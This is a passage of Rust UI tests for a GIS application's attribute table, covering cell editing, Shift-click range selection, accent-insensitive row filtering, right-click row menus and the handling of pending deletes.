    /// took the focus back every frame, so Enter never ended it and nothing was kept (#1182).
    #[test]
    fn a_value_typed_into_a_cell_is_kept_on_enter() {
        let mut app = RustGisApp::with_sample();
        let id = app.session.map().layers.first().map(|l| l.id).unwrap();
        app.session.table_layer = Some(id);
        app.run("tool.set", json!({"tool": "select"})).unwrap();
        let ds = &app.session.map().layer(id).unwrap().dataset;
        let col = (0..ds.fields.len()).find(|&c| matches!(ds.value(0, c), ValueRef::Text(_))).expect("a text field");
        let num = (0..ds.fields.len()).find(|&c| matches!(ds.value(0, c), ValueRef::Int(_) | ValueRef::Float(_))).expect("a number field");
        let fid: Vec<u64> = ds.features.iter().map(|f| f.id).collect();
        let key = ViewKey::Layer(app.session.map().layer(id).unwrap().instance_id());
        let value = |app: &RustGisApp, row: usize| app.session.map().layer(id).unwrap().dataset.value(row, col).to_string();
        let (first, second) = (value(&app, 0), value(&app, 1));
        let number = app.session.map().layer(id).unwrap().dataset.value(0, num).to_string();
        let schema = ds.fields.clone();
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            |ui, app: &mut RustGisApp| {
                let ctx = ui.ctx().clone();
                app.logic(&ctx);
                app.ui(ui);
            },
            app,
        );
        h.run_steps(4);
        let tool = h.state().session.tool;
        // Opened as a double-click opens it, the text selected by nothing: typing adds to it.
        h.state_mut().table.editing = Some(CellEdit::new(key, fid[0], col, first.clone(), &schema, None));
        h.run_steps(2);
        h.event(egui::Event::Text("Zed".into()));
        h.run_steps(2);
        h.key_press(egui::Key::Enter);
        h.run_steps(2);
        assert_eq!(value(h.state(), 0), format!("{first}Zed"));
        assert!(h.state().table.editing.is_none(), "the editor closed");
        // Escape: typed, then left as it was, the tool kept.
        h.state_mut().table.editing = Some(CellEdit::new(key, fid[1], col, second.clone(), &schema, None));
        h.run_steps(2);
        h.event(egui::Event::Text("Nope".into()));
        h.run_steps(2);
        h.key_press(egui::Key::Escape);
        h.run_steps(2);
        assert_eq!(value(h.state(), 1), second);
        assert!(h.state().table.editing.is_none(), "the editor closed");
        assert_eq!(h.state().session.tool, tool, "Escape left the cell, not the tool");
        // Shown another layer meanwhile (Ctrl+T), an open edit is dropped, not written there;
        // so is one left open when the table closes.
        h.state_mut().table.editing = Some(CellEdit::new(ViewKey::Layer(u64::MAX), fid[0], col, String::new(), &schema, None));
        h.run_steps(2);
        assert!(h.state().table.editing.is_none());
        // A number mistyped is refused, not written as null.
        h.state_mut().table.editing = Some(CellEdit::new(key, fid[0], num, String::new(), &schema, None));
        h.run_steps(2);
        h.event(egui::Event::Text("12a".into()));
        h.run_steps(2);
        h.key_press(egui::Key::Enter);
        h.run_steps(2);
        assert_eq!(h.state().session.map().layer(id).unwrap().dataset.value(0, num).to_string(), number);
        assert!(h.state().table.editing.is_none());
        // With editing turned off, a value isn't kept, and the table says why.
        h.state_mut().session.map_mut().editing.settings.enabled = false;
        let mark = h.state().session.notice_mark();
        h.state_mut().table.editing = Some(CellEdit::new(key, fid[0], col, String::new(), &schema, None));
        h.run_steps(2);
        h.event(egui::Event::Text("Off".into()));
        h.run_steps(2);
        h.key_press(egui::Key::Enter);
        h.run_steps(2);
        assert_eq!(value(h.state(), 0), format!("{first}Zed"));
        assert!(h.state().session.notices_since(mark).iter().any(|n| n.text.contains("editing is turned off")), "said why");
        h.state_mut().session.map_mut().editing.settings.enabled = true;
        h.state_mut().table.editing = Some(CellEdit::new(key, fid[0], col, String::new(), &schema, None));
        h.state_mut().session.table_layer = None;
        h.run_steps(2);
        assert!(h.state().table.editing.is_none(), "dropped when the table closed");
        // A standalone table's cell is edited the same way, its layer's view left alone.
        h.state_mut().run("layer.addDataText", json!({"fileName": "sites.csv", "text": "id,street\n1,Rue Cler\n"})).unwrap();
        let table = h.state().session.project.tables[0].id;
        let tfid = h.state().session.project.tables[0].dataset.features[0].id;
        let table_fields = h.state().session.project.tables[0].dataset.fields.clone();
        let table_instance = Some(h.state().session.project.tables[0].instance_id());
        h.state_mut().session.table_standalone = Some(table);
        h.run_steps(2);
        h.state_mut().table.editing = Some(CellEdit::new(ViewKey::Table(table), tfid, 1, "Rue Cler".into(), &table_fields, table_instance));
        h.run_steps(2);
        h.event(egui::Event::Text(" 2".into()));
        h.run_steps(2);
        h.key_press(egui::Key::Enter);
        h.run_steps(2);
        assert_eq!(h.state().session.project.tables[0].dataset.value(0, 1).to_string(), "Rue Cler 2");
        assert!(h.state().table.editing.is_none(), "the editor closed");
    }

    /// A click selects one row and anchors the range there. A Shift-click adds every row shown
    /// from the anchor to the click and leaves the anchor where it was, so the next Shift-click
    /// starts from the same row; the range is over the rows on screen, so after a sort it is the
    /// rows seen in between, not the rows stored in between. Ctrl (⌘) toggles one row and moves
    /// the anchor. A Shift-click with no anchor yet is a plain click.
    #[test]
    fn shift_click_selects_the_rows_shown_between_it_and_the_anchor() {
        use rustgis_engine::data::{Geometry, GeometryType};
        use rustgis_engine::geom::Coord;
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        // Stored in no order, so a sort by name shows the rows in another order than they are kept.
        let names = ["Mango", "Apple", "Pear", "Banana", "Cherry", "Fig"];
        let mut ds = Dataset::new("Places", GeometryType::Point, fields(&["Name"]));
        for (i, name) in names.iter().enumerate() {
            ds.push(Some(Geometry::Point(Coord::new(i as f64, 0.0))), vec![V::Text((*name).into())]);
        }
        let id = app.session.map_mut().add_dataset(ds);
        app.session.table_layer = Some(id);
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(2);
        let view = ViewKey::Layer(h.state().session.map().layer(id).unwrap().instance_id());
        let selected = |app: &RustGisApp| app.session.map().layer(id).unwrap().selection.clone();
        let anchor_row = |app: &RustGisApp| app.table.anchor.as_ref().map(|a| (a.view, a.row));

        // No anchor yet: a Shift-click is a plain click.
        h.get_by_label("Pear").click_modifiers(egui::Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [2], "with no anchor, a Shift-click picks its one row");

        // A plain click selects its row alone, and anchors the range there (Banana is row 3).
        h.get_by_label("Banana").click();
        h.run_steps(3);
        assert_eq!(selected(h.state()), [3]);
        assert_eq!(anchor_row(h.state()), Some((view, 3)));

        // Shift-click Fig (row 5): the rows between are Cherry (4) and Fig.
        h.get_by_label("Fig").click_modifiers(egui::Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [3, 4, 5], "the anchor, the row clicked and the rows between");
        assert_eq!(anchor_row(h.state()), Some((view, 3)), "the anchor stays where the range started");

        // Shift-click Apple (row 1), the other way: the range runs from Banana again.
        h.get_by_label("Apple").click_modifiers(egui::Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [1, 2, 3, 4, 5]);
        assert_eq!(anchor_row(h.state()), Some((view, 3)), "not from Fig, where the last Shift-click was");

        // Ctrl-click takes a row out, and moves the anchor to it (Pear, row 2).
        h.get_by_label("Pear").click_modifiers(egui::Modifiers::COMMAND);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [1, 3, 4, 5], "Ctrl-click removes its row");
        assert_eq!(anchor_row(h.state()), Some((view, 2)));

        // Shift-click Mango (row 0): the range starts at Pear (2), where the Ctrl-click was, so Pear
        // is back in; started at Apple (1), it would stay out.
        h.get_by_label("Mango").click_modifiers(egui::Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [0, 1, 2, 3, 4, 5], "the next range starts where the Ctrl-click was");

        // A plain click starts over. Sorted by name, the rows show as Apple, Banana, Cherry, Fig,
        // Mango, Pear (rows 1, 3, 4, 5, 0, 2): the rows between Cherry and Mango are Cherry, Fig and
        // Mango (4, 5, 0), not the rows stored between them (0 to 4). Even without re-clicking
        // Cherry after sorting, the anchor follows Cherry to its displayed position.
        h.get_by_label("Cherry").click();
        h.run_steps(3);
        assert_eq!(selected(h.state()), [4]);
        h.state_mut().table.sort = vec![(0, true)];
        h.run_steps(3);
        assert_eq!(anchor_row(h.state()), Some((view, 4)), "the anchor stays on Cherry across the sort");
        h.get_by_label("Mango").click_modifiers(egui::Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [0, 4, 5], "after a sort, the range is the rows shown between the two clicks");

        // When a filter hides the anchored row, Shift-click falls back to a plain click.
        h.state_mut().table.seed_filter_for_tests("a");
        h.run_steps(3);
        h.get_by_label("Pear").click_modifiers(egui::Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [2], "a Shift-click with a hidden anchor acts as a plain click");
        assert_eq!(anchor_row(h.state()), Some((view, 2)));
    }

    /// Deleting the anchored row clears the Shift-click anchor, and Ctrl/Cmd+Shift-clicking an
    /// already-selected row with no anchor acts as a plain click rather than toggling it off.
    #[test]
    fn shift_click_anchor_clears_on_delete_and_cmd_shift_fallback() {
        use egui::Modifiers;
        let (mut app, id) = places();
        app.session.table_layer = Some(id);
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(2);
        let selected = |app: &RustGisApp| app.session.map().layer(id).unwrap().selection.clone();

        // Pre-select row 0 without setting an anchor, then Ctrl/Cmd+Shift-click it:
        // Shift without an anchor must act as a plain click ("new"), not toggle it off.
        h.state_mut().run("select.rows", json!({"layer": id, "rows": [0], "mode": "new"})).unwrap();
        h.run_steps(2);
        assert!(h.state().table.anchor.is_none());
        let first_name = h.state().session.map().layer(id).unwrap().dataset.value(0, 0).to_string();
        h.get_by_label(&first_name).click_modifiers(Modifiers::SHIFT | Modifiers::COMMAND);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [0], "Ctrl/Cmd+Shift with no anchor selects the clicked row");

        // Deleting the anchored row invalidates the anchor so the next Shift-click picks only
        // the clicked row.
        let last_row = h.state().session.map().layer(id).unwrap().dataset.features.len() - 1;
        let last_name = h.state().session.map().layer(id).unwrap().dataset.value(last_row, 0).to_string();
        h.get_by_label(&last_name).click();
        h.run_steps(3);
        assert!(h.state().table.anchor.is_some());
        h.state_mut().run("edit.enable", json!({"on": true})).unwrap();
        h.state_mut().run("edit.delete", serde_json::Value::Null).unwrap();
        h.run_steps(3);
        assert!(h.state().table.anchor.is_none(), "deleting the anchored row clears the anchor");
        h.get_by_label(&first_name).click_modifiers(Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [0], "Shift-click after deleting anchor acts as a plain click");

        // Deleting the anchored last row and adding a new row before the next UI frame reuses the
        // deleted feature's id, yet the row allocation changes so the anchor must still clear.
        let last_row = h.state().session.map().layer(id).unwrap().dataset.features.len() - 1;
        let last_fid = h.state().session.map().layer(id).unwrap().dataset.features.row(last_row).unwrap().id();
        let last_name = h.state().session.map().layer(id).unwrap().dataset.value(last_row, 0).to_string();
        h.get_by_label(&last_name).click();
        h.run_steps(3);
        assert!(h.state().table.anchor.is_some());
        h.state_mut().session.run("edit.delete", &serde_json::Value::Null).unwrap();
        h.state_mut()
            .session
            .run(
                "edit.addFeature",
                &json!({
                    "layer": id,
                    "geometry": {"type": "Point", "coordinates": [99.0, 0.0]},
                    "attributes": {"Name": "Replacement"},
                }),
            )
            .unwrap();
        let reused_fid = h.state().session.map().layer(id).unwrap().dataset.features.row(last_row).unwrap().id();
        assert_eq!(reused_fid, last_fid, "the replacement feature reused the deleted row's id");
        h.run_steps(3);
        assert!(h.state().table.anchor.is_none(), "delete + add reusing the same fid clears the anchor");
        h.get_by_label(&first_name).click_modifiers(Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(h.state()), [0], "Shift-click after delete + add acts as a plain click");
    }

    /// Replacing an open standalone table under the same id clears the Shift-click anchor so
    /// the next Shift-click selects only the clicked row instead of a stale range.
    #[test]
    fn replacing_a_standalone_table_clears_its_shift_click_anchor() {
        use egui::Modifiers;
        let (mut app, _id) = places();
        let added = app.run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nEcho\nFoxtrot\nGolf\nHotel\n"})).unwrap();
        let table = added["id"].as_u64().and_then(|t| u32::try_from(t).ok()).unwrap();
        app.session.table_layer = None;
        app.session.table_standalone = Some(table);
        let mut h = window(app);

        h.get_by_label("Echo").click();
        h.run_steps(3);
        assert!(h.state().table.anchor.is_some());
        let data = h.state().session.project.table(table).unwrap().dataset.clone();
        assert_eq!(h.state_mut().session.project.put_table(data), table);
        h.run_steps(3);
        assert!(h.state().table.anchor.is_none(), "replacing a standalone table clears its anchor");
        h.get_by_label("Hotel").click_modifiers(Modifiers::SHIFT);
        h.run_steps(3);
        let tb_selected = crate::table::shown_table_selection(h.state()).map(|(_, rows)| rows.to_vec()).unwrap_or_default();
        assert_eq!(tb_selected, [3], "Shift-click in a replaced table selects only the clicked row");
    }

    /// A Shift-click ranges over the rows shown in a standalone table too, from the row last
    /// clicked: the selection is the table view's own, as a plain click's is.
    #[test]
    fn a_shift_click_ranges_over_a_standalone_tables_rows() {
        use egui::Modifiers;
        let (mut app, _id) = places();
        let added = app.run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nEcho\nFoxtrot\nGolf\nHotel\n"})).unwrap();
        let table = added["id"].as_u64().and_then(|t| u32::try_from(t).ok()).unwrap();
        app.session.table_layer = None;
        app.session.table_standalone = Some(table);
        let mut h = window(app);
        let selected = |h: &Window| crate::table::shown_table_selection(h.state()).map(|(_, rows)| rows.to_vec()).unwrap_or_default();

        h.get_by_label("Foxtrot").click();
        h.run_steps(3);
        h.get_by_label("Hotel").click_modifiers(Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(&h), [1, 2, 3], "the rows shown from Foxtrot to Hotel");
        assert_eq!(
            h.state().table.anchor.as_ref().map(|a| (a.view, a.row)),
            Some((ViewKey::Table(table), 1)),
            "the anchor stays where the range started"
        );
        let depth = h.state().session.undo_depth();
        h.get_by_label("Echo").click_modifiers(Modifiers::SHIFT);
        h.run_steps(3);
        assert_eq!(selected(&h), [0, 1, 2, 3], "the range runs from Foxtrot, where it started");
        assert_eq!(h.state().session.undo_depth(), depth, "selecting a table's rows is no Undo step");
    }

    /// Filter rows finds a name with accents typed without them, and one typed with them (#5577),
    /// while keeping Hangul syllables, Japanese voiced marks and mark-only queries distinct.
    #[test]
    fn filter_rows_ignores_accents() {
        let values = ["Ürümqi", "Ōsaka", "Zagreb", "Ñandú", "가", "각", "か", "が", "क्त", "का"].map(|v| V::Text(v.into()));
        for (typed, want) in [
            ("urumqi", "Ürümqi"),
            ("OSAKA", "Ōsaka"),
            ("ürüm", "Ürümqi"),
            ("u\u{308}rumqi", "Ürümqi"),
            ("nandu", "Ñandú"),
            ("zág", "Zagreb"),
            ("가", "가"),
            ("か", "か"),
            ("्", "क्त"),
        ] {
            assert_eq!(row_order(&values, true, typed, None), shown(&[V::Text(want.into())]), "{typed}");
        }
    }

    /// Ctrl+A takes the rows Filter rows leaves, of a layer or a standalone table, whatever the
    /// sort, and every row once the filter is cleared.
    #[test]
    fn select_all_takes_only_the_rows_a_filter_leaves() {
        let (app, id) = places();
        let mut h = window(app);
        let ctrl_a = |h: &mut Window| {
            h.key_press_modifiers(egui::Modifiers::COMMAND, egui::Key::A);
            h.run_steps(3);
        };
        let selected = |h: &Window| h.state().session.map().layer(id).unwrap().selection.clone();
        h.get_by_label("Alpha").click();
        h.run_steps(3);
        h.state_mut().table.seed_filter_for_tests("l");
        h.run_steps(3);
        ctrl_a(&mut h);
        assert_eq!(selected(&h), [0, 2, 3], "Bravo is hidden");
        h.state_mut().table.seed_filter_for_tests("");
        h.run_steps(3);
        ctrl_a(&mut h);
        assert_eq!(selected(&h), [0, 1, 2, 3]);
        h.state_mut().table.seed_filter_for_tests("l");

        let added =
            h.state_mut().run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nEcho\nFoxtrot\nGolf\nHotel\n"})).unwrap();
        h.state_mut().session.table_layer = None;
        h.state_mut().session.table_standalone = added["id"].as_u64().and_then(|t| u32::try_from(t).ok());
        h.run_steps(3);
        let selected = |h: &Window| crate::table::shown_table_selection(h.state()).map(|(_, rows)| rows.to_vec()).unwrap_or_default();
        ctrl_a(&mut h);
        assert_eq!(selected(&h), [0, 1, 2, 3], "the layer's filter hides none of the table's rows");
        h.state_mut().table.seed_filter_for_tests("ot");
        // Set after the table is first shown, which clears the layer's sort.
        h.state_mut().table.sort = vec![(0, false)];
        h.run_steps(3);
        assert_eq!(rows_left_shown(h.state_mut()), Some(vec![3, 1]), "sorted descending");
        ctrl_a(&mut h);
        assert_eq!(selected(&h), [1, 3], "Foxtrot and Hotel");
        h.state_mut().table.seed_filter_for_tests("");
        h.run_steps(3);
        ctrl_a(&mut h);
        assert_eq!(selected(&h), [0, 1, 2, 3]);
    }

    /// A right-click on a row selects it, or keeps a selection it is in, and opens its menu, whose
    /// rows act on those features of this layer alone: Zoom To; Copy; Delete, in one step to undo
    /// and greyed while editing is off; and Copy Value for the cell clicked, the only row a
    /// standalone table's menu can choose.
    #[test]
    fn right_clicking_a_row_opens_its_menu() {
        use egui_kittest::kittest::NodeT;
        use rustgis_engine::data::{Geometry, GeometryType};
        use rustgis_engine::geom::Coord;
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let points = |name: &str, rows: &[(&str, f64, f64)]| {
            let mut ds = Dataset::new(name, GeometryType::Point, fields(&["Name"]));
            for &(name, x, y) in rows {
                ds.push(Some(Geometry::Point(Coord::new(x, y))), vec![V::Text(name.into())]);
            }
            ds
        };
        let other = app.session.map_mut().add_dataset(points("Other", &[("Elsewhere", 1.0, 1.0)]));
        let places = [("Alpha", 10.0, 20.0), ("Bravo", 40.0, -30.0), ("Charlie", -70.0, 5.0)];
        let id = app.session.map_mut().add_dataset(points("Places", &places));
        app.session.table_layer = Some(id);
        app.session.run("edit.enable", &json!({"on": true})).unwrap();
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(2);
        let names = |app: &RustGisApp, layer: u32| -> Vec<String> {
            app.session.map().layer(layer).unwrap().dataset.features.column(0).map(|v| v.to_string()).collect()
        };
        let selected = |app: &RustGisApp, layer: u32| app.session.map().layer(layer).unwrap().selection.clone();

        // A row that isn't selected is selected alone, as a click on it does: the selection in
        // another layer goes too.
        h.state_mut().run("select.rows", json!({"layer": other, "rows": [0]})).unwrap();
        h.run_steps(2);
        h.get_by_label("Bravo").click_secondary();
        h.run_steps(3);
        assert_eq!(selected(h.state(), id), [1], "the right-click selected the row");
        assert!(selected(h.state(), other).is_empty(), "as a click does, in every layer");
        for row in ["Zoom To", "Remove from Selection", "Copy Ctrl+C", "Copy Value", "Delete Delete"] {
            assert!(h.query_by_label(row).is_some(), "{row} is in the menu");
        }
        h.get_by_label("Zoom To").click();
        h.run_steps(3);
        let at = h.state().session.map().camera.center_lonlat();
        assert!((at.x - 40.0).abs() < 1e-3 && (at.y + 30.0).abs() < 1e-3, "zoomed to Bravo, not {at:?}");
        assert!(h.query_by_label("Zoom To").is_none(), "choosing a row closes the menu");

        h.get_by_label("Charlie").click_secondary();
        h.run_steps(3);
        h.get_by_label("Copy Value").click();
        h.step();
        assert_eq!(h.state().ui.copy_out.as_deref(), Some("Charlie"));
        // The Feature ID cell opens the menu too, and its value is the feature's id.
        let at = egui::pos2(h.get_by_label("Feature ID").rect().center().x, h.get_by_label("Charlie").rect().center().y);
        h.event(egui::Event::PointerMoved(at));
        h.step();
        for pressed in [true, false] {
            h.event(egui::Event::PointerButton {
                pos: at,
                button: egui::PointerButton::Secondary,
                pressed,
                modifiers: egui::Modifiers::NONE,
            });
            h.step();
        }
        h.run_steps(2);
        h.get_by_label("Copy Value").click();
        h.step();
        let charlie = h.state().session.map().layer(id).unwrap().dataset.features.row(2).unwrap().id();
        assert_eq!(h.state().ui.copy_out.clone(), Some(charlie.to_string()));

        // A row inside a selection keeps it, and the menu acts on it all; the selection in another
        // layer, which Delete would take too, is left behind.
        h.state_mut().run("select.rows", json!({"layer": other, "rows": [0]})).unwrap();
        h.state_mut().run("select.rows", json!({"layer": id, "rows": [0, 2], "mode": "new"})).unwrap();
        h.state_mut().run("select.rows", json!({"layer": other, "rows": [0], "mode": "add"})).unwrap();
        h.run_steps(2);
        h.get_by_label("Charlie").click_secondary();
        h.run_steps(3);
        assert_eq!(selected(h.state(), id), [0, 2]);
        assert_eq!(selected(h.state(), other), [0], "opening the menu changed nothing");
        assert!(h.query_by_label("Zoom To 2 Rows").is_some());
        // No key beside Copy here, which would take the other layer's row too. The table's Delete
        // key leaves that row, as the menu's Delete does.
        assert!(h.query_by_label("Copy 2 Rows Ctrl+C").is_none() && h.query_by_label("Delete 2 Rows Delete").is_some());
        h.get_by_label("Copy 2 Rows").click();
        h.run_steps(3);
        let text = h.state().ui.copy_out.clone().unwrap();
        assert!(text.contains("Alpha") && text.contains("Charlie"), "{text}");
        assert!(!text.contains("Bravo") && !text.contains("Elsewhere"), "{text}");
        h.state_mut().run("select.rows", json!({"layer": other, "rows": [0], "mode": "add"})).unwrap();
        h.run_steps(2);
        h.get_by_label("Charlie").click_secondary();
        h.run_steps(3);
        h.get_by_label("Delete 2 Rows Delete").click();
        h.run_steps(3);
        assert_eq!(names(h.state(), id), ["Bravo"]);
        assert_eq!(names(h.state(), other), ["Elsewhere"], "only this table's rows went");

        h.state_mut().run("edit.undo", json!({})).unwrap();
        h.run_steps(2);
        assert_eq!(names(h.state(), id), ["Alpha", "Bravo", "Charlie"], "one Undo restores them");

        // One row, deleted alone and brought back by one Undo.
        h.state_mut().run("select.clear", json!({})).unwrap();
        h.run_steps(2);
        h.get_by_label("Alpha").click_secondary();
        h.run_steps(3);
        h.get_by_label("Delete Delete").click();
        h.run_steps(3);
        assert_eq!(names(h.state(), id), ["Bravo", "Charlie"]);
        h.state_mut().run("edit.undo", json!({})).unwrap();
        h.run_steps(2);
        assert_eq!(names(h.state(), id), ["Alpha", "Bravo", "Charlie"]);

        // The fields change under an open menu: the cell it was opened on may be another field's
        // now, so the menu closes rather than copy that one's value.
        h.get_by_label("Bravo").click_secondary();
        h.run_steps(3);
        assert!(h.query_by_label("Copy Value").is_some());
        h.state_mut().run("edit.addField", json!({"layer": id, "name": "Rank", "type": "long"})).unwrap();
        h.run_steps(3);
        assert!(h.query_by_label("Copy Value").is_none(), "the menu closed");

        h.state_mut().run("edit.enable", json!({"on": false})).unwrap();
        h.run_steps(2);
        h.get_by_label("Bravo").click_secondary();
        h.run_steps(3);
        assert!(h.get_by_label("Delete Delete").accesskit_node().is_disabled(), "editing is off");
        assert!(!h.get_by_label("Zoom To").accesskit_node().is_disabled());
        h.get_by_label("Remove from Selection").click();
        h.run_steps(3);
        assert!(selected(h.state(), id).is_empty());

        let table = h.state_mut().run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nDelta\n"})).unwrap();
        h.state_mut().session.table_layer = None;
        h.state_mut().session.table_standalone = table["id"].as_u64().and_then(|id| u32::try_from(id).ok());
        h.run_steps(2);
        h.get_by_label("Delta").click_secondary();
        h.run_steps(3);
        for row in ["Zoom To", "Copy"] {
            assert!(h.get_by_label(row).accesskit_node().is_disabled(), "{row} can't act on a table's row");
        }
        // The right-click selected the row: it can leave the selection, and is deleted while
        // editing is on.
        assert!(!h.get_by_label("Remove from Selection").accesskit_node().is_disabled());
        assert!(h.get_by_label("Delete Delete").accesskit_node().is_disabled(), "editing is off");
        h.get_by_label("Copy Value").click();
        h.step();
        assert_eq!(h.state().ui.copy_out.as_deref(), Some("Delta"));
    }

    /// A value typed in a standalone table's cell while a Delete of its rows is still to land isn't
    /// written (its row number would name another record once the Delete lands), and says so;
    /// once it has landed, a value is written again. Only the table is drawn, so the Delete waits
    /// until the test lands it.
    #[test]
    fn a_cell_isnt_written_while_a_delete_of_its_table_is_pending() {
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let added = app.run("layer.addDataText", json!({"fileName": "sites.csv", "text": "Name\nEcho\nFoxtrot\nGolf\n"})).unwrap();
        let table = added["id"].as_u64().and_then(|t| u32::try_from(t).ok()).unwrap();
        app.session.table_standalone = Some(table);
        app.run("edit.enable", json!({"on": true})).unwrap();
        app.reads_off_frame = true;
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).with_max_steps(64).build_ui_state(
            {
                // The app's frame once, for its fonts; after that the table alone, which lands
                // nothing.
                let mut first = true;
                move |ui, app: &mut RustGisApp| {
                    if std::mem::take(&mut first) {
                        app.logic(&ui.ctx().clone());
                    }
                    show(app, ui);
                }
            },
            app,
        );
        h.run_steps(3);
        let names = |h: &egui_kittest::Harness<RustGisApp>| -> Vec<String> {
            let t = &h.state().session.project.table(table).unwrap().dataset;
            (0..t.features.len()).map(|r| t.value(r, 0).to_string()).collect()
        };
        let edit_row = |h: &mut egui_kittest::Harness<RustGisApp>, row: usize, text: &str| {
            let t = h.state().session.project.table(table).unwrap();
            let (fid, fields, instance) = (t.dataset.features.row(row).unwrap().id(), t.dataset.fields.clone(), Some(t.instance_id()));
            h.state_mut().table.editing = Some(CellEdit::new(ViewKey::Table(table), fid, 0, String::new(), &fields, instance));
            h.run_steps(2);
            h.event(egui::Event::Text(text.into()));
            h.run_steps(2);
            h.key_press(egui::Key::Enter);
            h.run_steps(2);
        };
        assert!(h.state_mut().run_by_user("edit.delete", json!({"table": table, "rows": [0]})).unwrap().get("started").is_some());
        let mark = h.state().session.notice_mark();
        edit_row(&mut h, 1, "Zulu");
        assert!(
            h.state().session.notices_since(mark).iter().any(|n| n.text.contains("wasn't written") && n.text.contains("Zulu")),
            "said: {:?}",
            h.state().session.notices_since(mark)
        );
        let end = std::time::Instant::now() + std::time::Duration::from_secs(60);
        while crate::readjob::land(h.state_mut()) {
            assert!(std::time::Instant::now() < end, "the delete never landed");
            std::thread::sleep(std::time::Duration::from_millis(5)); // test-wait: the queued table delete lands on its worker
        }
        h.run_steps(2);
        assert_eq!(names(&h), ["Foxtrot", "Golf"], "the delete landed and no value went to another record");
        edit_row(&mut h, 0, "Zulu");
        // The value is a table write too, on the worker: landed here as the Delete was.
        let end = std::time::Instant::now() + std::time::Duration::from_secs(60);
        while crate::readjob::land(h.state_mut()) {
            assert!(std::time::Instant::now() < end, "the value never landed");
            std::thread::sleep(std::time::Duration::from_millis(5)); // test-wait: the queued cell write lands on its worker
        }
        assert_eq!(names(&h), ["Zulu", "Golf"], "with nothing pending, the value is written");
    }

    /// A table's selected rows go to `edit.delete` as runs: consecutive rows as one `[first, last]`,
    /// a row alone as its number, so every row of a large table is one value.
    #[test]
    fn selected_rows_are_sent_as_runs() {
        assert_eq!(rows_param(&[]), Some(json!([])));
        assert_eq!(rows_param(&[4]), Some(json!([4])));
        assert_eq!(rows_param(&[0, 1, 2, 5, 7, 8]), Some(json!([[0, 2], 5, [7, 8]])));
        let all: Vec<usize> = (0..1_000_000).collect();
        assert_eq!(rows_param(&all), Some(json!([[0, 999_999]])));
        let limit = rustgis_engine::cmd::edit::table_delete_run_limit();
        let scattered: Vec<_> = (0..=limit).map(|row| row * 2).collect();
        assert!(rows_param(&scattered).is_none());
        assert_eq!(rows_param(&[usize::MAX - 1, usize::MAX]), Some(json!([[usize::MAX - 1, usize::MAX]])));
    }

    /// Calculate Field and its preview use the shown table view's selected source rows, refuse a
    /// retained selection the view no longer shows, and use every row when none is selected
    /// (#5559).
    #[test]
    fn calculate_field_dialog_sends_selected_table_rows() {
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let added = app.run("layer.addDataText", json!({"fileName": "rows.csv", "text": "name,n\nd,4\na,1\nc,3\nb,2\n"})).unwrap();
        let id = added["id"].as_u64().and_then(|id| u32::try_from(id).ok()).unwrap();
        let table = app.session.project.table(id).unwrap().clone();
        // These are source rows, regardless of the view sorting them by name before they were
        // clicked: a scattered selection is encoded without display positions.
        app.session.table_standalone = Some(id);
        app.table.sort = vec![(0, true)];
        app.table.select_table_rows(&table, &[3, 1, 2], "new");
        app.dialogs.open_on_table("calculateField", &app.session, id).unwrap();
        assert_eq!(calculation_rows(&app, id).unwrap(), [1, 2, 3]);
        let p = crate::dialogs::calculation_params(&app, json!({"field": "n", "expression": "n * 10"})).unwrap();
        assert_eq!(p, json!({"table": id, "rows": [[1, 3]], "field": "n", "expression": "n * 10"}));

        app.session.table_standalone = None;
        let error = calculation_rows(&app, id).unwrap_err();
        assert_eq!(error, "The table's selected rows aren't shown. Open the table to calculate them, or clear its selection.");
        assert_eq!(crate::dialogs::calculation_params(&app, json!({"field": "n", "expression": "n * 10"})).unwrap_err(), error);

        app.table.select_table_rows(&table, &[], "new");
        assert!(calculation_rows(&app, id).unwrap().is_empty());
        let p = crate::dialogs::calculation_params(&app, json!({"field": "n", "expression": "n * 10"})).unwrap();
        assert_eq!(p, json!({"table": id, "field": "n", "expression": "n * 10"}));
    }

    /// Rows added to or taken from a standalone table's selection keep it sorted and once each,
    /// whether changed in place (a few) or rebuilt (many).
    #[test]
    fn a_tables_selection_stays_sorted_as_rows_are_added_and_taken_away() {
        let mut app = RustGisApp::with_sample();
        let text = format!("Name\n{}", (0..200).map(|i| format!("r{i}\n")).collect::<String>());
        let added = app.run("layer.addDataText", json!({"fileName": "rows.csv", "text": text})).unwrap();
        let id = added["id"].as_u64().and_then(|t| u32::try_from(t).ok()).unwrap();
